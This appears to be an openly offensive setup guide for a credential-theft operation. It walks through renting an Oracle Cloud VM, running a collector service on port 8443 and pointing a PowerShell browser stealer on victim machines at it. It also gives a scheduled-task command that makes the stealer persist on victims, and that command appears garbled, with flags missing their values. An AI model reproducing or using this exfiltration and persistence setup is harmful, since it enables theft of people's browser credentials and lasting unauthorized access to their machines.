# Step 1: Get Oracle Cloud Always Free VM
# Go to https://cloud.oracle.com/free-tier and create a VM
# OS: Ubuntu 22.04 x64
# RAM: 24 GB, vCPUs: 4 ARM

# Step 2: SSH into the VM and run setup.sh
# This creates the Postgres database and table

# Step 3: Copy collector.py to the VM and make it executable
# The script listens on port 8443 for POST requests

# Step 4: Configure your attacker machine to POST to the endpoint
# From stealer.ps1: Invoke-RestMethod -Uri "https://<VM-IP>:8443/collect" ...

# Optional persistence: Create a scheduled task on victim to re-run stealer.ps1 every 24 hours
schtasks /create /tn "Browser Stealer" /trg "\WindowsPowerShell\v1.0\powershell.exe" /st /sc /rl /f C:\stealer.ps1
